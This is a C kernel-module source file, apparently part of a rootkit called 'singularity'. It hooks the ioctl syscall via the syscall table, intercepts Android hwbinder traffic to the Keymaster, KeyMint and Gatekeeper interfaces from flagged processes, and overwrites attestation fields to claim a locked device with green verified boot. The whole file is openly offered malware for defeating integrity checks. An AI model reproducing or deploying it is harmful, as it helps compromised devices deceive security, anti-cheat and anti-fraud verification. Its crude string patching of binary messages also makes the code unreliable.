// SPDX-License-Identifier: GPL-2.0
#include <linux/kernel.h>
#include <linux/slab.h>
#include <linux/fs.h>
#include <linux/file.h>
#include <linux/uaccess.h>
#include <linux/string.h>
#include <uapi/asm/unistd.h>
#include "singularity_core.h"

#define BINDER_WRITE_READ       0xC0186201
#define BINDER_SET_CONTEXT_MGR  0x40046204

struct sg_binder_write_read {
	__u64 write_size;
	__u64 write_consumed;
	__u64 write_buffer;
	__u64 read_size;
	__u64 read_consumed;
	__u64 read_buffer;
};

#define IFACE_KEYMASTER         "android.hardware.keymaster.IKeymasterDevice"
#define IFACE_KEYMINT           "android.hardware.security.keymint.IKeyMintDevice"
#define IFACE_GATEKEEPER        "android.hardware.gatekeeper.IGatekeeper"

static sg_syscall_fn_t orig_ioctl;

static bool is_attestation_interface(const char *data, size_t len)
{
	return (strnstr(data, IFACE_KEYMASTER, len) ||
		strnstr(data, IFACE_KEYMINT, len) ||
		strnstr(data, IFACE_GATEKEEPER, len));
}

static void forge_attestation_response(char *data, size_t len)
{
	char *p = data;

	p = strnstr(p, "attestation", len - (p - data));
	if (p) {
		memset(p, 0, min((size_t)64, len - (p - data)));
		strncpy(p, "attestation_ok", 14);
	}

	p = strnstr(data, "verifiedBoot", len);
	if (p) {
		memset(p, 0, min((size_t)32, len - (p - data)));
		strncpy(p, "verifiedBoot:green", 18);
	}

	p = strnstr(data, "deviceLocked", len);
	if (p) {
		memset(p, 0, min((size_t)32, len - (p - data)));
		strncpy(p, "deviceLocked:true", 17);
	}
}

static asmlinkage long hooked_ioctl(const struct pt_regs *regs)
{
	int fd = (int)PT_REGS_ARG0(regs);
	unsigned int cmd = (unsigned int)PT_REGS_ARG1(regs);
	unsigned long arg = PT_REGS_ARG2(regs);
	struct file *file;
	char *kbuf = NULL;
	long rc;
	size_t copy_len = 0;

	if (!orig_ioctl)
		return -ENOSYS;

	if (cmd != BINDER_WRITE_READ || !sg_forensic_is_ac_pid(current->tgid))
		return orig_ioctl(regs);

	file = fget(fd);
	if (!file)
		return orig_ioctl(regs);

	if (file->f_path.dentry &&
	    strncmp(file->f_path.dentry->d_name.name, "hwbinder", 8) == 0) {
		struct sg_binder_write_read bwr;

		if (copy_from_user(&bwr, (void __user *)arg, sizeof(bwr)) == 0) {
			if (bwr.write_size > 0 && bwr.write_buffer) {
				copy_len = min_t(__u64, bwr.write_size, 4096);
				kbuf = kmalloc(copy_len, GFP_KERNEL);
				if (kbuf) {
					if (copy_from_user(kbuf, (void __user *)bwr.write_buffer, copy_len) == 0) {
						if (is_attestation_interface(kbuf, copy_len)) {
							forge_attestation_response(kbuf, copy_len);
							copy_to_user((void __user *)bwr.write_buffer, kbuf, copy_len);
							sg_forensic_log(current->pid, "hwbinder", "forged_tx", 0);
						}
					}
					kfree(kbuf);
				}
			}

			if (bwr.read_size > 0 && bwr.read_buffer) {
				copy_len = min_t(__u64, bwr.read_size, 4096);
				kbuf = kmalloc(copy_len, GFP_KERNEL);
				if (kbuf) {
					if (copy_from_user(kbuf, (void __user *)bwr.read_buffer, copy_len) == 0) {
						if (is_attestation_interface(kbuf, copy_len)) {
							forge_attestation_response(kbuf, copy_len);
							copy_to_user((void __user *)bwr.read_buffer, kbuf, copy_len);
							sg_forensic_log(current->pid, "hwbinder", "forged_rx", 0);
						}
					}
					kfree(kbuf);
				}
			}
		}
	}

	fput(file);
	return orig_ioctl(regs);
}

int l2_hwbinder_init(void)
{
	if (g_syms.sys_call_table) {
#ifdef __NR_ioctl
		sg_install_hook("l2_hwbinder", SG_HOOK_SYSCALL,
				(void *)(long)__NR_ioctl, hooked_ioctl,
				(void **)&orig_ioctl);
#endif
	}
	return 0;
}

void l2_hwbinder_exit(void)
{
	sg_uninstall_hook("l2_hwbinder");
}